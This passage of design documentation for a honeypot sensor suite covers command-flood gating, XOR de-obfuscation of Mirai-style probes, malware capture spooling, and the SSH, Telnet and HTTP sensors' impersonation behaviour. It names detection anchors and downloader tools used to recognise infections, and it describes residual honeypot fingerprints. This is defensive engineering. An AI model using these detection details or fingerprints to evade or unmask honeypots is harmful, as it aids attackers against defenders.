  is not a plain command event. Logins and connections never pass through the shell;
  `honeypot_file_download` (a fetch verb's URL or an echo-loader's derived stage-2 URL), every
  `honeypot_malware_upload` (`exec_stdin`, `shell_stdin`, `echo_loader` captures), the
  per-session `binary`, `command_cap` and `download_cap` markers and the summaries themselves are
  passed through untouched and spend nothing.
- **The summary.** A command event over the budget is counted into its network's summary for the
  window: one `honeypot_command_exec` with `command_summary: true`, written when the window ends
  (checked each second) and at shutdown (within 2 s,
  `crates/sensor-telnet/src/main.rs#SHUTDOWN_FLUSH_TIMEOUT`,
  `crates/sensor-ssh/src/main.rs#SHUTDOWN_FLUSH_TIMEOUT`,
  `crates/sensor-adb/src/main.rs#SHUTDOWN_FLUSH_TIMEOUT`). Its keys are in
  [events-and-signals](events-and-signals.md#command-summary-keys). A window that suppressed
  nothing writes nothing. A session's end does not write the summary early: its window outlives
  it, so the bot's next session is still measured against the same first sightings.
- **Bounded.** The bucket table holds 4096 networks with eviction; the window table 1024
  networks, each with at most 128 shape digests, 64 addresses, 8 samples of at most 256 bytes and 32 session
  ids; a network arriving while it is full is counted in one `overflow` summary without first
  sightings (`crates/sensor-framework/src/command_flood.rs#CommandEventGate::admit_at`). The
  worst case is a few MiB per sensor.
- **What it leaves.** With the defaults a source that keeps sending writes at most 200 + 12 a
  minute of individual command events, plus per minute one first sighting per shape, one first
  event per address and one summary. The observed loop (the 53-line session, four at once from
  one address, a new round every 30 s) is 4,240 command events in ten minutes ungated and 407
  individual events plus 10 summaries with the gate
  (`crates/sensor-framework/src/command_flood.rs#the_observed_loader_loop_is_bounded_by_burst_rate_shapes_and_addresses`).

### Command de-obfuscation

`command_codec.rs` decodes single-byte-XOR obfuscated telnet/shell probes
(LZRD-Mirai style) (`crates/sensor-framework/src/command_codec.rs`).
`detect_key` brute-forces keys `1..=255` and locks the key that yields printable
ASCII containing an anchor token (`/bin/busybox`, `busybox`, `enable`, `system`,
`/bin/sh`); plaintext returns `None` (`crates/sensor-framework/src/command_codec.rs#ANCHORS`, `crates/sensor-framework/src/command_codec.rs#detect_key`). `MAX_DETECT_ATTEMPTS = 8`
(`crates/sensor-framework/src/command_codec.rs#MAX_DETECT_ATTEMPTS`) caps key-less detection attempts per session to bound the brute-force CPU
cost; after 8 misses the session is treated as plaintext for good (`crates/sensor-framework/src/command_codec.rs#CommandCodec::decode`).

### Capture sanitization

`sanitize_value(input, max_len)` is the shared chokepoint every attacker string
clears before entering an event, closing CR/LF/ANSI log injection
(`crates/sensor-framework/src/sanitize.rs#sanitize_value`). Fixed order: collapse CR/LF/tab
runs to one space; strip ANSI CSI escapes, C0/C1 controls, DEL, bidi and
zero-width characters; NFC normalize; UTF-8-boundary-safe truncate to `max_len`
bytes (`crates/sensor-framework/src/sanitize.rs#sanitize_value`, `crates/sensor-framework/src/sanitize.rs#is_dangerous`, `crates/sensor-framework/src/sanitize.rs#truncate_to_len`). `to_hex_bounded` hex-encodes byte-derived fields, safe by
alphabet (`crates/sensor-framework/src/sanitize.rs#to_hex_bounded`).

### Quarantine spool

`QuarantineSpool::new(dir, max_file_size, global_budget)` stores captured bodies
named by their SHA-256 (never the attacker filename, so traversal is impossible),
with 0640 permissions and re-hash-on-read fail-closed integrity
(`crates/sensor-framework/src/spool.rs#QuarantineSpool`).

- `store(body)` rejects `FileSizeExceeded` when `size > max_file_size`, dedups on
  an existing hash (no extra budget), reserves budget under the spool's accounting lock, and rejects `BudgetExhausted` past `global_budget`
  (`sensor-framework/src/spool.rs#store`, `sensor-framework/src/spool.rs#reserve_budget`). A body is written to a staging file at 0640,
  synced, then hard-linked to its digest name (`sensor-framework/src/spool.rs#publish`, `sensor-framework/src/spool.rs#write_and_seal`).
- `new()` recovers used bytes by scanning the directory at startup so a restart
  does not reset the ceiling (`sensor-framework/src/spool.rs#QuarantineSpool`, `sensor-framework/src/spool.rs#scan_existing_usage`).
- **SSH, FTP, ADB, Telnet (binary payloads only), and TFTP spool bodies.** FTP, ADB and TFTP use `max_file_size` =
  10_000_000 (10&nbsp;MB) (SSH uses 16&nbsp;MiB, `SPOOL_MAX_FILE_BYTES`) and `global_budget` = 100_000_000 (100&nbsp;MB). Redis,
  HTTP, SMTP, cred, and catchall never write a body to a spool (confirmed
  by absence of `QuarantineSpool`/`CaptureHandoff` in those crates).

### Capture hand-off

`CaptureHandoff` moves capture off the connection's response path so a capture
never delays the reply - response latency must not leak whether a capture happened
(`crates/sensor-framework/src/handoff.rs`). `submit(job)` is backed by
`mpsc::try_send` and never blocks: a full queue drops the job, returns
`CaptureDropped`, increments `dropped_count`, and logs at power-of-two totals
(`crates/sensor-framework/src/handoff.rs#CaptureHandoff::submit`). Every spooling sensor sets `capture_queue_size` = **64**
(`crates/sensor-ssh/src/server.rs#serve`, `crates/sensor-ftp/src/lib.rs#CAPTURE_QUEUE_SIZE`,
`crates/sensor-adb/src/lib.rs#CAPTURE_QUEUE_SIZE`). Exactly one worker drains the queue strictly sequentially
(`start_worker` panics on a second call), so `spool.store` is never called
concurrently (`crates/sensor-framework/src/handoff.rs#CaptureHandoff::start_worker`). `orig_name` is sanitized and capped at
`MAX_ORIG_NAME_LEN = 255` (`crates/sensor-framework/src/handoff.rs#MAX_ORIG_NAME_LEN`, `crates/sensor-framework/src/handoff.rs#process_job`); a spool refusal is counted in
`spool_refused_count` and the upload event is still emitted, without a `sample` and marked `stored: false` with a `not_stored_reason` (`crates/sensor-framework/src/handoff.rs#CaptureHandoff::spool_refused_count`, `crates/sensor-framework/src/handoff.rs#process_job`); a panicking event builder
is isolated with `catch_unwind` and the worker continues (`crates/sensor-framework/src/handoff.rs#process_job`).

### Event emission

`EventEmitter::append(event)` serializes to one NDJSON line, opens the log with
`O_APPEND` (atomic concurrent appends on local storage), then `write_all` +
`flush`; a serialize/append failure never partially writes a line
(`crates/sensor-framework/src/emit.rs#EventEmitter::append`). The log directory must be local
storage - NFS `O_APPEND` can race (`crates/sensor-framework/src/emit.rs#EventEmitter::append`).

## Per-protocol capture behavior

Every sensor normalizes the peer via `normalize_dual_stack`, resolves `wan_ip` from
the local address, emits `honeypot_connection` (authenticated=false) at accept, and
sanitizes all attacker strings. Signal-type semantics are owned by
[`events-and-signals.md`](events-and-signals.md).

### sensor-ssh

Impersonates OpenSSH on Ubuntu (conventional port 22). Performs a full real SSH
handshake using the crate's own crypto primitives, then presents the fake shell and
captures SCP/SFTP transfers.

- **Handshake / crypto.** The offer is rendered from one table per KEXINIT slot
  (`crates/sensor-ssh/src/transport/algorithms.rs#Kex`,
  `crates/sensor-ssh/src/transport/algorithms.rs#HostKeyAlgorithm`,
  `crates/sensor-ssh/src/transport/algorithms.rs#Cipher`,
  `crates/sensor-ssh/src/transport/algorithms.rs#Mac`,
  `crates/sensor-ssh/src/transport/mod.rs#build_kexinit`), and the client's lists are negotiated
  against the same tables per RFC 4253 section 7.1: for each list, the first algorithm the
  client names that the sensor also supports
  (`crates/sensor-ssh/src/transport/algorithms.rs#negotiate`). Currently: KEX
  `curve25519-sha256`, its pre-standard name `curve25519-sha256@libssh.org`,
  `ecdh-sha2-nistp256` and `diffie-hellman-group14-sha256`
  (`crates/sensor-ssh/src/transport/kex.rs#perform_kex_server`), host key
  `ssh-ed25519` (loaded-or-generated and persisted so it is stable across restarts), ciphers in
  OpenSSH 8.9's order `chacha20-poly1305@openssh.com`, `aes128-ctr`, `aes192-ctr`, `aes256-ctr`,
  `aes128-gcm@openssh.com`, `aes256-gcm@openssh.com`, MACs `hmac-sha2-256-etm@openssh.com`,
  `hmac-sha2-512-etm@openssh.com`, `hmac-sha1-etm@openssh.com`, `hmac-sha2-256`,
  `hmac-sha2-512`, `hmac-sha1` (negotiated only for a direction whose cipher is not an AEAD),
  compression `none` (`crates/sensor-ssh/src/main.rs#main`). Each cipher frames its own packets
  (`crates/sensor-ssh/src/transport/packet_cipher.rs#PacketCipher`). Banner default is the persona OpenSSH version
  (`crates/sensor-ssh/src/main.rs#DEFAULT_BANNER`). A residual HASSHServer distinguishability
  from the narrower KEXINIT offer is a tracked follow-up.
- **Offered by OpenSSH 8.9 but not by the sensor.** `rsa-sha2-256` and `rsa-sha2-512` host
  keys: the only RSA implementation in the dependency tree is the `rsa` crate, a release candidate
  with RUSTSEC-2023-0071 (a timing side channel on private-key operations, no fixed release),
  which `deny.toml` accepts only as a dependency of the SSH test client. Linking it into the
  sensor would put that advisory in a production binary, so it is left out until the owner
  decides to accept it or the crate is fixed. A client that offers no host key but RSA is refused
  and logged like any other mismatch (`negotiation_failed` `host_key`). Also not offered:
  `sntrup761x25519-sha512@openssh.com` and the other post-quantum exchanges, `ecdh-sha2-nistp384`
  and `-nistp521`, `diffie-hellman-group16-sha512`, `-group18-sha512` and
  `-group-exchange-sha256`, an `ecdsa-sha2-nistp256` host key, and the UMAC MACs. The
  `client_kex` lists on handshake-end events show whether any client population needs one of
  them.
- **No common algorithm.** A client whose lists share nothing with the sensor's (any of key
  exchange, host key, either cipher, either MAC when its cipher is not an AEAD, compression) is
  sent `SSH_MSG_DISCONNECT` with reason 3
  (key exchange failed) and the description `no matching key exchange method found` (or the host
  key, cipher, MAC or compression equivalent), and the connection is closed
  (`crates/sensor-ssh/src/transport/mod.rs#refuse_and_close`). Before this it was sent nothing and
  held its connection until the idle timeout. A `first_kex_packet_follows` guess that the
  negotiation shows wrong is dropped unread, as RFC 4253 section 7 requires, and counted in the
  client-to-server sequence number (section 6.4), so the first encrypted client packet is
  number 4; a right guess is used as the exchange's first packet.
- **Cost and throttle of `diffie-hellman-group14-sha256`.** Measured on the release binary over
  whole loopback connections that send KEXINIT and one key-exchange packet, with the sensor's CPU
  read from `/proc`: 3.50-3.73 ms per group14 connection against 0.90-1.15 ms for
  `curve25519-sha256`, so a group14 connection costs about 3-4 times a curve25519 one. The two
  modular exponentiations (`crates/sensor-ssh/src/transport/kex.rs#dh_group14_server`) are about
  2.7 ms of the group14 figure. The concurrency and per-source caps bound simultaneous
  connections, not their rate, and a client can send a trivial value and spend no CPU of its own,
  so unthrottled about 200 group14 connections per second (0.75 core over 3.6 ms) from one source
  would fill the unit's `CPUQuota=75%` (`deploy/sensor-ssh.service`) and slow every other
  session of the process.
  The owner decided on 2026-10-15 to keep offering group14 in OpenSSH 8.9's order and throttle it
  (`crates/sensor-ssh/src/transport/group14_gate.rs`). The exponentiation runs on the blocking
  pool, not on one of the sensor's two async workers, and one process-wide permit
  (`GROUP14_PERMITS`) is held for twice the exchange's cost, which holds group14 to half a core
  (about 140 exchanges a second) and leaves 25 points of the quota for everything else; a
  concurrency cap alone would still allow a full core, above the quota. A client that negotiates
  group14 while the permit is taken waits at most `GROUP14_WAIT` (2 s), then is sent
  `SSH_MSG_DISCONNECT` with reason 12 (too many connections) and the description `too many
  concurrent diffie-hellman-group14-sha256 exchanges, try again or use another key exchange
  method`, and the connection is closed. Its handshake-end `honeypot_session_end` event ends
  `malformed_input` (the framework has no refusal ending) with `kex_refused` `group14_busy`.
  `curve25519` and `ecdh-sha2-nistp256` clients never touch the gate and are answered while it is
  full (`crates/sensor-ssh/tests/group14_throttle.rs`). The permit is taken after the client's
  exchange value has arrived, so a connection that never sends it holds nothing.
- **Known limit: the packets before key exchange are counted, not typed.** The server reads a
  fixed number of unencrypted packets (the KEXINIT, an optional discarded guess, then the
  exchange's first message), so an `SSH_MSG_IGNORE` or `SSH_MSG_DEBUG` that a client sends in
  that window (RFC 4253 section 11 allows them at any time) would be read as the key-exchange
  value and fail the exchange. No scanner or OpenSSH client seen sends one there; it is not
  handled, and a change would be separate work.
- **Connection event at accept.** `honeypot_connection` (`authenticated=false`) is emitted
  once per connection at accept, before the version exchange, like every other TCP sensor
  (`crates/sensor-ssh/src/server.rs#handle_session`, `crates/sensor-ssh/src/auth.rs#AuthState::emit_connection_event`).
  A scanner that reads the banner and leaves, a client that sends a bad version string, and a
  bare TCP probe are therefore recorded, and the fleet probe's "socket answered" check sees a
  line for port 22. Nothing later emits a second connection event. It was previously emitted
  only after key exchange, so those three produced no event.
- **Handshake end.** A connection that ends before key exchange completes (banner grab, bare
  probe, non-SSH bytes, a stalled or truncated handshake) emits one `honeypot_session_end`
  (telemetry, never scored) with `end_reason` (`peer_closed`, `idle_timeout`, `malformed_input`,
  or `transport_error`), `phase` (`version_exchange` or `key_exchange`), `duration_ms`, and
  `client_version` (sanitized, bounded) when the client's identification line arrived
  (`crates/sensor-ssh/src/auth.rs#AuthState::handshake_end_event`). Once the client's KEXINIT has
  parsed, the event also carries `client_kex`, the client's offered lists (`kex`, `host_key`,
  `cipher_c2s`, `cipher_s2c`, `mac_c2s`, `mac_s2c`, `compression_c2s`, `compression_s2c`, each
  sanitized and cut at 1024 bytes), so an operator can see which algorithms a client that never
  got a session was asking for. A refusal for no common algorithm ends `malformed_input` (the
  framework has no refusal ending) with `negotiation_failed` naming the list that failed:
  `kex`, `host_key`, `cipher_c2s`, `cipher_s2c` or `compression`. A connection that completes
  key exchange emits none (its later endings are recorded on the capture events), and none is
  emitted when `max_duration` cancels the handler. The sensor still proceeds into key exchange
  after a non-`SSH-` identification line; the line is not rejected.
- **Auth** (`auth.rs`): **accepts every credential and method** - reaching userauth
  is itself crypto proof the peer is real - except `none`, which is rejected with
  `USERAUTH_FAILURE` listing `publickey,password` to defeat the
  `PreferredAuthentications=none` probe (`crates/sensor-ssh/src/auth.rs#AuthState::handle_userauth`, `crates/sensor-ssh/src/auth.rs#build_userauth_failure`). Captures sanitized `username`
  and `method` in `honeypot_login_attempt`; the **password is read only to advance
  the parser and is never stored, logged, or emitted** (`crates/sensor-ssh/src/auth.rs`, `crates/sensor-ssh/src/auth.rs#AuthState::handle_userauth`). String
  cap `MAX_METADATA_STRING_LEN = 255` (`crates/sensor-ssh/src/auth.rs#MAX_METADATA_STRING_LEN`).
- **Channel table:** one connection may hold several channels, each with its own
  handler and its own flow-control state, keyed by the client's sender-channel number
  (mirrored as the server id). The table is capped at `MAX_CHANNELS_PER_CONNECTION`
  = 10; a valid `session` open past the cap, or reusing an id already in the table, is
  refused with `SSH_OPEN_RESOURCE_SHORTAGE` ("channel limit reached") so an OPEN flood
  cannot pin unbounded shells. Only `session` channels are confirmed; `direct-tcpip`,
  every other type, and a zero peer max-packet are refused at open with
  `SSH_OPEN_UNKNOWN_CHANNEL_TYPE` - this closes off attacker-directed proxying by
  construction (`crates/sensor-ssh/src/server.rs#MAX_CHANNELS_PER_CONNECTION`, `crates/sensor-ssh/src/channel.rs#handle_channel_open`, `crates/sensor-ssh/src/channel.rs#build_channel_open_resource_shortage`).
  A channel the server has already closed stays in the table until the peer's CLOSE
  arrives, and meanwhile refuses new requests and drops further data.
- **Flow control** (RFC 4254 section 5.2, per channel): the server advertises
  `INITIAL_WINDOW_SIZE` 2 MiB and `CHANNEL_MAX_PACKET_SIZE` 32 KiB on every
  confirmation. Server-to-client output honors the **peer's** window and max packet:
  output is queued per channel and emitted in chunks of at most `min(peer max packet,
  32 KiB, remaining peer window)`, stopping at a zero peer window and resuming only on
  that channel's `WINDOW_ADJUST`, so a 2 MiB reply is never one oversized packet.
  Output waiting for a peer that is not reading is bounded: a channel holding one line's
  worth of unsent output (8 MiB) or its connection two lines' worth runs no further line
  until the peer reads, input that arrives meanwhile waits in order, and all of it is charged
  to a 64 MiB output budget (`crates/sensor-ssh/src/server.rs#OUTPUT_BUDGET_BYTES`; see
  [capacity planning](../operations/capacity-planning.md#ssh-sensor-worst-case-memory)).
  Client-to-server data is counted as it is consumed, and the server sends
  `WINDOW_ADJUST` once the consumed bytes reach half the initial window (1 MiB)
  (`crates/sensor-ssh/src/server.rs#next_frame`, `crates/sensor-ssh/src/server.rs#flush_channel_output`, `crates/sensor-ssh/src/server.rs#build_channel_window_adjust`, `crates/sensor-ssh/src/channel.rs#INITIAL_WINDOW_SIZE`, `crates/sensor-ssh/src/channel.rs#CHANNEL_MAX_PACKET_SIZE`).
- **Channel requests** (`channel.rs`, dispatched in `handle_session`): `pty-req` (sets
  a flag on the channel), `shell`, `exec <cmd>` and `subsystem sftp` are accepted only
  on a channel still awaiting its handler; any other subsystem or request type (`env`,
  `window-change`, `signal`) is not acted on. A reply is sent **only when `want_reply`
  is set**: `CHANNEL_SUCCESS` if accepted, `CHANNEL_FAILURE` for an unknown or refused
  request (`crates/sensor-ssh/src/channel.rs#handle_channel_request`, `crates/sensor-ssh/src/channel.rs#ChannelAction`, `crates/sensor-ssh/src/server.rs#build_channel_failure`).
  A `shell` or `exec` is also refused while the session is over its memory limit, or while the
  session memory pool has under 512 KiB left and the session would pass its floor with that much
  added; a session within its floor is accepted and the session holding the most above its share
  is asked to let go (`crates/sensor-ssh/src/server.rs#shell_room`, `crates/sensor-framework/src/session_memory.rs#make_room`).
  What sessions within their floor RESERVE past a full pool is capped at 13,421,773 bytes at once
  (`crates/sensor-ssh/src/server.rs#SESSION_OVERDRAFT_CAP_BYTES`): past it a `shell` or `exec` is
  refused the same way, and a running line is stopped with its session kept, until room returns.
  The cap bounds reserved room, not live bytes: a session it refuses keeps what it allocated, and
  key exchange, login and packet allocations are never stopped by it, so the worst case is not
  closed (see the table in [capacity planning](../operations/capacity-planning.md#ssh-sensor-worst-case-memory)).
  Room returns when the session asked to let go ends, and no other is asked meanwhile. One
  blocked inside a write to a peer that is not reading is not woken: it ends at the write
  deadline (the idle timeout, 60 s, restarted by every byte the peer accepts) or `max_duration`
  (600 s), so a newcomer may be refused for up to 600 s, and asks chain one session at a time.
- **Interactive shell vs exec:** the `pty-req` flag selects terminal behavior. With a
  pty the shell prints its state-derived prompt, echoes typed bytes, converts bare LF
  to CR-LF with `onlcr`, and sends both streams merged on `CHANNEL_DATA`. Without a pty
  (an `exec`, or `shell` with no `pty-req`) there is no echo or prompt, LF is left
  untouched, and stderr is sent as `CHANNEL_EXTENDED_DATA` type 1
  (`SSH_EXTENDED_DATA_STDERR`) while stdout stays on `CHANNEL_DATA`. `exec <cmd>` runs
  once in the exec-mode shell (noninteractive bash diagnostics); `scp -t ` starts the
  SCP receiver, `subsystem sftp` the SFTP handler. An exec command that reads its standard
  input (see [Fake shell](#fake-shell-ssh-telnet-adb)) is held with the channel open: the
  channel's data is its input, collected while the window is replenished as usual, until the
  client's `CHANNEL_EOF`, a `CHANNEL_CLOSE` (the command is killed and nothing is sent), the
  capture ceiling, or the session's end. With a pty the input is a terminal (echo, Ctrl-D,
  Ctrl-C), without one a pipe. At the shell, a typed line that reads its input takes the bytes
  after it (with a pty, each line until the command has what it reads for, or to Ctrl-D; without
  one, to the channel's EOF) and the prompt returns when it ends; those bytes are its input and
  are not also offered to the binary-payload capture
  (`crates/sensor-ssh/src/server.rs#ChannelHandler`). A shell without a pty reads a pipe as
  bash does: no prompt, no `TERM`, `SSH_TTY` or `.bashrc` variables, no history, a bare `sh`
  reads the rest of the input as its script, and the client's `CHANNEL_EOF` ends the shell
  with the last command's status. `MAX_LINE_LEN = 8192`
  (`crates/sensor-ssh/src/server.rs#handle_session`, `crates/sensor-ssh/src/server.rs#build_channel_extended_data`, `crates/sensor-ssh/src/server.rs#MAX_LINE_LEN`, `crates/sensor-framework/src/shell/mod.rs#onlcr`).
- **Exec lifecycle:** a one-shot exec sends its queued output, then `exit-status`
  (`want_reply` false), then `CHANNEL_EOF`, then `CHANNEL_CLOSE`, each only once all
  queued output has drained, so a window-stalled reply still ends cleanly. A command that
  reads no input does this at the request, whether or not the client ever sends EOF; one held
  for its input does it when the input ends. An interactive shell that exits takes the same
  path. A peer `CHANNEL_EOF` is a half-close and does not cut queued output; it ends a held
  command's input (`crates/sensor-ssh/src/server.rs#build_exit_status`, `crates/sensor-ssh/src/server.rs#build_channel_eof`, `crates/sensor-ssh/src/server.rs#build_channel_close`, `crates/sensor-ssh/src/server.rs#finish_exec`).
- **Write deadline:** the session stream is wrapped once in `TimeoutStream`, so a write
  or flush pending past `idle_timeout` fails rather than letting a peer that stops
  reading (a zero window with a full socket buffer) stall the handler; the egress budget
  is charged per data chunk and ends the session once spent (`crates/sensor-ssh/src/timeout_stream.rs#TimeoutStream`, `crates/sensor-ssh/src/server.rs#classify_read_failure`).
- **Capture** (`transfer.rs`): captures **inbound writes only, never serves reads**
  (`crates/sensor-ssh/src/transfer.rs`). SCP receive mode parses the `C<mode> <size> <name>` header and streams
  the body to `honeypot_malware_upload`. SFTP v3 subset supports INIT/VERSION,
  OPEN (write-mode only), WRITE, CLOSE→capture; every other verb returns
  `SSH_FX_OP_UNSUPPORTED` (`crates/sensor-ssh/src/transfer.rs#SftpHandler::feed`, `crates/sensor-ssh/src/transfer.rs#SftpHandler::handle_open`). Caps: `MAX_CAPTURE_BODY` 10_000_000,
  `SFTP_MAX_FILE_BODY` 10_000_000, `SFTP_MAX_OPEN_HANDLES` 64,
  `SFTP_MAX_SESSION_BYTES` 20_000_000, `SFTP_MAX_PACKET_SIZE` 262_144
  (`crates/sensor-ssh/src/transfer.rs#MAX_CAPTURE_BODY`, `crates/sensor-ssh/src/transfer.rs#SFTP_MAX_FILE_BODY`, `crates/sensor-ssh/src/transfer.rs#SFTP_MAX_OPEN_HANDLES`, `crates/sensor-ssh/src/transfer.rs#SFTP_MAX_SESSION_BYTES`, `crates/sensor-ssh/src/transfer.rs#SFTP_MAX_PACKET_SIZE`). A body past its cap is kept as a prefix and emitted with
  `truncated: true` plus the real `wire_size` (an `exec_stdin` or `shell_stdin` capture cut at the SSH capture limit
  differs: its `wire_size` is a lower bound, the limit plus at most the one data packet, at most 32 KiB, that crossed it; a `binary_shell_payload` records the full size). A transfer still open when the session
  ends (SCP before its trailer, SFTP handles never CLOSEd) is kept as a capture with
  `complete: false` rather than dropped.
- **Spool:** 10&nbsp;MB / 100&nbsp;MB, hand-off queue 64 (`crates/sensor-ssh/src/server.rs#serve`).
- **Bounds:** common defaults (deliberately identical to Telnet), `max_concurrent`
  256 (`crates/sensor-ssh/src/main.rs#DEFAULT_MAX_CONCURRENT`).
- **Emits:** `honeypot_connection`, `honeypot_login_attempt`,
  `honeypot_command_exec`, `honeypot_file_download` (via shell),
  `honeypot_malware_upload` (SCP/SFTP, a binary shell payload, a command's standard input).
  Shell and exec channels share the connection's handle on the sensor's
  [command-event budget](#command-event-budget-ssh-telnet-adb): repeats past it become one
  `command_summary` event per source network per minute.

### sensor-telnet

Impersonates a Telnet login (conventional port 23). Negotiates IAC, accepts any
credential, then presents the fake shell.

- **IAC** (`telnet.rs`): sends `IAC WILL ECHO` and `IAC WILL SGA` at connect;
  answers client `WILL <opt>`→`DONT` and `DO <opt>`→`WONT` (except its own offered
  ECHO/SGA), never replies to `WONT`/`DONT` (RFC 854 loop avoidance) (`crates/sensor-telnet/src/telnet.rs#negotiation_preamble`,
  `crates/sensor-telnet/src/telnet.rs#IacFilter::process`). The IAC/subnegotiation stripper survives being split across
  reads (`crates/sensor-telnet/src/telnet.rs#IacFilter::process`).
- **Flow** (`crates/sensor-telnet/src/handler.rs#handle_connection`): writes the persona issue banner and
  `<host> login:` prompt; reads the username (cap `MAX_USERNAME_LEN = 255`);
  prompts `Password:` and reads the password **read-only, then drops it, never
  stored or logged** (`crates/sensor-telnet/src/handler.rs#handle_connection`); accepts unconditionally and emits
  `honeypot_login_attempt` (authenticated=true); enters the FakeShell. Echoes typed
  characters, hides password characters, prints the active level's prompt, and closes
  only when the shell reports `close_session` (see below). `MAX_LINE_LEN` 8192
  (`crates/sensor-telnet/src/handler.rs#LineReader`). The reader keeps what it read off the
  socket and cuts lines from it only as they are wanted, so a typed line that reads its input
  (`cat > f`) takes the raw bytes after it, as a terminal, until Ctrl-D or until the command has
  the lines it reads for (`read x`), the same input model as
  the SSH shell (`crates/sensor-telnet/src/handler.rs#LineReader::read_held`). The rest of a
  CR-LF or CR-NUL Enter already read stays with its line. The binary-payload capture keeps the
  bytes the line reader consumed, so input a command consumed is captured once, as that.
- **Data encoder** (`crates/sensor-telnet/src/handler.rs#encode_telnet_data`): every
  application byte the client reads (issue banner, login and password prompts,
  typed-character echo, shell output, shell prompt) goes through one encoder and the
  one writer built on it (`crates/sensor-telnet/src/handler.rs#write_telnet_data`). Order is fixed: ONLCR (every LF
  becomes CR-LF, all other bytes untouched, no UTF-8 assumption, `crates/sensor-framework/src/shell/mod.rs#onlcr`), then
  the optional per-session XOR codec (applied only where a shell exists: the shell
  reply, its prompt, and the first prompt after login pass the `FakeShell`; the
  pre-login banner, prompts and typed-character echo pass `None` and get ONLCR and IAC
  doubling only), then RFC 854 doubling of every literal `0xFF` data byte. Negotiation
  bytes (the connect preamble and the filter's `DONT`/`WONT` replies) bypass the
  encoder through the raw writer because their `0xFF` bytes are protocol markers, not
  data (`crates/sensor-telnet/src/handler.rs#write_raw`, `crates/sensor-framework/src/shell/mod.rs#FakeShell`). Egress is charged on the encoded length.
- **Session end** (`crates/sensor-telnet/src/handler.rs#handle_connection`): when the shell's result has
  `close_session` set (the outer shell exited, not a nested `exit`,
  `crates/sensor-framework/src/shell/mod.rs#CommandResult`), the sensor writes that output once through the encoder
  with no prompt appended, records `CaptureEnd::ClientLogout`, and drops the
  connection. Every other exit (peer close, idle timeout, failed write, spent egress)
  records its own ending (`crates/sensor-framework/src/handoff.rs#CaptureEnd`).
- **Write deadline** (`crates/sensor-telnet/src/handler.rs#write_raw`): every write, negotiation replies and
  in-reader echo included, is wrapped in a timeout of the connection's `idle_timeout`
  (`crates/sensor-framework/src/bounds.rs#ConnectionBounds`). A timed-out or failed write ends the session (recorded as
  `TransportError` where a capture is armed), so a client that stops reading cannot
  hold the handler on a blocked `write_all`.
- **Infected-source hold** (`crates/sensor-telnet/src/infected_hold.rs#InfectedHold`): a
  Mirai-family loader repeats its infection every minute or two for as long as the target keeps
  answering; on a real device the bot replaces telnetd, so the port closes and the loader moves
  on. When a session ends having run a file it fetched (`wget`, `curl`, `tftp`, `ftpget`) or
  assembled from typed bytes (an ELF, or a file of more than one write) natively, its source
  is held (`crates/sensor-framework/src/shell/mod.rs#FakeShell::infection_completed`: status 0 from
  a file with a fetch origin or an assembled-program digest). A build for another CPU
  (Exec format error), a download never run, a one-`echo` script and an assembled downloader that
  cannot reach its stage-2 server (status 1) do not count, so a per-architecture loop is held only
  once its native build runs. For the hold, default 6 h, new connections from that source are
  closed with `SO_LINGER` 0, so the peer reads a reset, before any banner, event or session
  slot is spent (`crates/sensor-telnet/src/lib.rs#reset`). Other sources are served as ever; the
  first session is recorded exactly as without the hold. A source is an IPv4 address or an IPv6
  /64; the table holds 4096 sources, evicting the one expiring soonest, lives in memory only and is
  empty after a restart. The hold is marked when the session ends or is cut off at
  `max_duration`. `PROPOLIS_TELNET_INFECTED_HOLD_SECS` sets it (`0` to `604800`; `0` turns the
  hold off and the startup log says so; anything else refuses to start). Refusals are counted
  per source and in total, and one journal line a minute names the count, the distinct sources
  and the five most refused; no event is written for a refusal. **Residual difference from a
  closed port:** the kernel completes the handshake (a SYN-ACK is sent) before the reset, where a
  closed port answers the SYN itself with an RST; a scanner that judges the port by the handshake
  alone can tell.
- **Bounds:** common defaults, `max_concurrent` 256. Spools only shell-phase evidence: a binary
  shell payload and the standard input a command read; there is no file-transfer protocol.
- **Emits:** `honeypot_connection`, `honeypot_login_attempt`,
  `honeypot_command_exec`, `honeypot_file_download` (via shell), `honeypot_malware_upload` (a
  binary shell payload, a command's standard input). A looping loader's repeated commands past
  the [command-event budget](#command-event-budget-ssh-telnet-adb) become one `command_summary`
  event per source network per minute; its logins, connections, captures and derived URLs keep
  their own events.
- **Protocol probes.** A session whose first bytes are another protocol's opening (TLS, RDP, SMB,
  HTTP, SSH, SIP, RTSP, DNS, JDWP, Redis, X11, MQTT, SOCKS, VNC, ADB, PostgreSQL) is recorded as
  a `catchall_probe` event with `probe_protocol`, not as a malware sample. Anything that carries
  an executable or archive signature, or sent more than 4096 bytes, stays a sample. Details and
  the metadata keys: [events and signals](events-and-signals.md#protocol-probes-on-the-telnet-port).

### sensor-http

Impersonates **Ubuntu-packaged nginx 1.18.0** (conventional port 80).

- **The portal** (`crates/sensor-http/src/portal.rs#respond`). `/` leads to the sign-in page of a
  made-up customer portal, with admin pages behind it (orders, users, files, settings, a database
  export) over [the same data](#the-made-up-business) as MySQL and Redis. It carries no real product's name or look.
  A canary always signs in; any other password does for about one in eight combinations of source,
  name and password, always the same ones, so a guessing run gets in and two random probes almost
  never do (`crates/sensor-http/src/portal.rs#accepts`). An upload is acknowledged and only its
  name remembered: a script requested from `/uploads` afterwards answers an empty 200, and its
  commands arrive in the recorded query string. Nothing sent is stored or served back. What a
  visitor did is one fixed label in `metadata.portal`: `login_refused`, `login_accepted`,
  `admin_viewed`, `orders_viewed`, `users_viewed`, `settings_viewed`, `files_viewed`,
  `export_downloaded`, `file_uploaded`, `uploaded_script_requested`, `upload_requested` or
  `git_config_read`. It does not make the event `authenticated` and earns no score.
- **Behavior** (`handler.rs`): `SERVER_BANNER = "nginx/1.18.0 (Ubuntu)"`. Beside the portal, serves
  `/robots.txt`, plus `/.env`, `/.git/HEAD` and `/.git/config` when
  [canary credentials](../operations/canaries.md) are on; GET/HEAD only, other methods
  give an nginx 405 and unknown paths an nginx 404 (`crates/sensor-http/src/handler.rs#build_response`). Static 200s carry
  Last-Modified/ETag/Accept-Ranges and a regenerated `Date` header. Captures
  method, path, query, user-agent, host, and a body preview into one
  `honeypot_command_exec` (`crates/sensor-http/src/handler.rs#handle_connection`). That event is
  `authenticated=false` unless the request matches an attack signature
  (`crates/sensor-http/src/attack.rs#classify`): then it is `authenticated=true` and carries
  `metadata.http_attack`, a list drawn from the classes in
  `crates/sensor-http/src/attack.rs#CLASSES`. The sensor still answers every request as before and
  blocks nothing; the flag is what lets the source reach the operator-approved feed. A request that
